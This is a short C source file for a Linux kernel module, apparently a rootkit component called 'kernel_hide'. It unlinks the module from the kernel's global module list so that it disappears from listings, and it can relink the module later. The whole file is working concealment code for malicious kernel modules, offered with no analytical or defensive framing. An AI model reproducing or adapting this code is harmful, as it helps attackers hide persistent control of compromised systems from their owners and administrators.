#include "hide_module.h"

static struct list_head *module_list_prev = NULL;
static struct list_head *module_list_next = NULL;
static bool module_list_hidden = false;

int hide_module_from_list(void)
{
    struct module *mod = this_module_ptr;
    
    if (!mod || module_list_hidden)
        return 0;
    
    module_list_prev = mod->list.prev;
    module_list_next = mod->list.next;
    
    list_del_init(&mod->list);
    
    module_list_hidden = true;
    pr_info("kernel_hide: Module unlinked from global module list\n");
    
    return 0;
}

void restore_module_list(void)
{
    struct module *mod = this_module_ptr;
    
    if (!mod || !module_list_hidden)
        return;
    
    if (module_list_prev && module_list_next) {
        list_add(&mod->list, module_list_prev);
    }
    
    module_list_hidden = false;
    pr_info("kernel_hide: Module restored to global module list\n");
}